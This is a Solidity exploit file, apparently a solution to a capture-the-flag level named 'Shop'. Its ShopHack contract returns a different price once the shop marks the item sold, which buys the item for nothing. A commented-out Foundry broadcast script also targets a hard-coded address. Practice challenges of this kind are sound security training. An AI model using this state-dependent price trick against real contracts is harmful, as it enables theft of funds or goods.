// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Shop,IBuyer} from "z_levels/Shop.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";


// contract ShopAttack is IBuyer{

//     Shop public shop;

//     constructor(address _shop) {
//         shop = Shop(_shop);
//     }

//     function price() external view returns(uint256){
//         return shop.isSold() ? 0 : 100;
//     }
// }


// contract ShopScript is Script{

//     function run() external{
//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
//         ShopAttack attack = new ShopAttack(0x73379d8B82Fda494ee59555f333DF7D44483fD58);
//         attack.price();
//         vm.stopBroadcast();
//     }
// }

contract ShopHack is IBuyer{

    Shop public shop;

    constructor(address _target){
        shop = Shop(_target);
    }

    function price() external view returns(uint256){
        return shop.isSold() ? 0 : 100;
    }

    function attack() external {
        shop.buy();
    }

}